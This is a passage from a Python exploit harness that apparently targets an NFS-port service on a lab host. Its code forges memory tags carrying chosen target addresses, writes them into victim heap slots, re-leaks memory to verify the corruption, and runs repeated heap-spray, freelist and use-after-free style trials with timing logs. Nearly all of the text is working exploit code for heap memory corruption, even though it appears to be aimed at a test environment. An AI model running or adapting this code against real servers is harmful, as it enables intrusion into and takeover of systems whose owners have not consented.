        chosen = sorted(ok, key=lambda x: x[1])[:len(targets)]   # asc dst idx
        tg = sorted(targets, key=lambda x: -x[1])                # desc address
        checks, plan = [], []
        for (src_i, dst_i, off), (kind, tgt) in zip(chosen, tg):
            uid = FUID | dst_i
            if taglen == 42:
                tgt_tag = bytearray(42)
                struct.pack_into("<I", tgt_tag, 1, uid)
                struct.pack_into("<I", tgt_tag, 5, 0)
                struct.pack_into("<Q", tgt_tag, 9, 0)
                struct.pack_into("<I", tgt_tag, 0x11, 0)
                struct.pack_into("<Q", tgt_tag, 0x19, 0)
                struct.pack_into("<Q", tgt_tag, 0x21, tgt)
                tgt_tag[41] = tail & 0xFF
                tgt_tag = bytes(tgt_tag)
            else:
                tgt_tag = W.Ch.forge_tag(tgt, uid=uid)
            stf = st_seq(ch, s, src_i, tgt_tag, 1)
            st2_, blob2 = ch.replay(s, t["i"], q)
            if not blob2 or len(blob2) < DATALEN:
                return None, dict(out, err="re-leak failed")
            b2 = blob2[-DATALEN:] if len(blob2) > DATALEN else blob2
            ck = chunk_view(b2, off)     # off = the victim slot's start
            ck["pass"] = (ck["prin"] == tgt and ck["gi"] == 0
                          and ck["rawp"] == 0 and ck["targ"] == 0
                          and ck["gss"] == 0 and ck["flags"] == 0x0E
                          and ck["datalen"] == 0 and ck["uid"] == uid)
            ck.update(kind=kind, src=src_i, dst=dst_i, off="%#x" % off,
                      target="%#x" % tgt, st=stf,
                      leak_prin="%#x" % ck["prin"], leak_gi="%#x" % ck["gi"],
                      leak_raw="%#x" % ck["rawp"], leak_targ="%#x" % ck["targ"],
                      leak_gss="%#x" % ck["gss"],
                      leak_uid="%#x" % ck["uid"])
            checks.append(ck)
            now = P.read_slot(kc, by[list(by)[0]]["addr"]) if False else None
            plan.append(dict(kind=kind, src=src_i, dst=dst_i,
                             addr="%#x" % (base + off), target=tgt, uid=uid,
                             ok=bool(ck["pass"]), st=stf))
        # disarm the arm writer (RULE 3)
        ds = None
        try:
            ds = st_seq(ch, s, w["i"], W.Ch.disarm_tag(), 1)
        except Exception:                                # noqa: BLE001
            pass
        out.update(checks=checks, plan=plan, disarm=ds,
                   ok=all(c["pass"] for c in checks),
                   arm=dict(w=w["i"], t=t["i"], q="%#x" % q))
        if not out["ok"]:
            out["err"] = "blob cred check failed"
        return (out["plan"] if out["ok"] else None), out
    out["err"] = out.get("err") or "no usable (writer,victim) pair above an arm"
    return None, out


def mode_q3(a):
    lab = Lab(a)
    q3 = Q3(lab, a)
    L("[q3] cumh=%#x sh=%#x" % (q3.cumh, q3.sh))
    out = dict(trials=[], leak=[], broken=[])
    n = a.n
    for i in range(n):
        r = q3_trial(q3, leakverify=bool(a.leakverify),
                     broken=bool(a.broken))
        r["i"] = i
        out["trials"].append(r)
        L("[q3 %02d] bait=%s triple=%s free=%s hunt=%s spray=%s consec=%s "
          "norepair=%s delay=%s err=%s %.1fs"
          % (i, r.get("bait"), r.get("triple"), r.get("free_A"),
             r.get("hunt"), (r.get("spray") or {}).get("landing"),
             r.get("consecutive"), r.get("no_repair"), r.get("delay"),
             r.get("err"), r.get("secs", 0)))
        if r.get("freelist"):
            L("        freelist=%s vconn_same_page=%s" % (r["freelist"],
                                                          r.get("vconn_same_page")))
        with open(a.json, "w") as fh:
            json.dump(out, fh, indent=1, default=_js)
    return 0


# ------------------------------------------------------------------ main
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=("smoke", "q1", "q2", "q3"))
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--n", type=int, default=150)
    ap.add_argument("--cells", default="0")
    ap.add_argument("--variants", default="8:4")
    ap.add_argument("--leakverify", type=int, default=0)
    ap.add_argument("--broken", type=int, default=0)
    ap.add_argument("--tdcap", type=float, default=4.0)
    ap.add_argument("--recycle", type=int, default=0)
    ap.add_argument("--arm", type=int, default=0)
    ap.add_argument("--json", default="experiments/rate_kestrel.json")
    a = ap.parse_args()
    if a.mode == "smoke":
        return mode_smoke(a)
    return dict(q1=mode_q1, q2=mode_q2, q3=mode_q3)[a.mode](a)


# ------------------------------------------------------------------ smoke
def mode_smoke(a):
    lab = Lab(a)
    for k in range(3):
        t0 = time.time()
        r0 = lab.rpc
        s, sess, m = lab.victim()
        pages = collections.Counter(x["page"] for x in m)
        an = lab.page_anchor_pages(m)
        L("[smoke%d] create+prime+find %.2fs rpc=%d sess=%#x slots=%d pages=%s"
          % (k, time.time() - t0, lab.rpc - r0, sess, len(m), dict(pages)))
        L("          anchors=%d offs=%s" % (
            len(an), [("%#x" % d["page"], "%#x" % d["w"]["off"],
                       "%#x" % d["t"]["off"]) for d in an[:4]]))
        for d in an[:2]:
            r = page_metrics(lab, s.gid0, d["page"] + 0x1000,
                             set(x["gi"] for x in m if x["gi"] > 0xFFF),
                             dict(lab.ch.gid_bases))
            v = vote_feasible(lab, m, s.gid0, d)
            L("          watched %#x kind=%s run=%d@%s vis=%d@%s live=%d "
              "n_gi=%d votes=%s agree2=%s"
              % (r["page"], r["kind"], r["run"], r["run_at"], r["run_vis"],
                 r["run_vis_at"], r["run_live_vis"], r["n_gi"], v["votes"],
                 v["agree2"]))
            a2 = arm_anchor(lab, s, d)
            L("          arm=%s" % (a2,))
        if k == 0:
            t1 = time.time()
            for kk in range(2):
                s2, _, m2 = lab.victim()
            L("[smoke] 2 more victims in %.1fs" % (time.time() - t1))
    L("[smoke] cost %s" % lab.cost())
    return 0


if __name__ == "__main__":
    sys.exit(main())
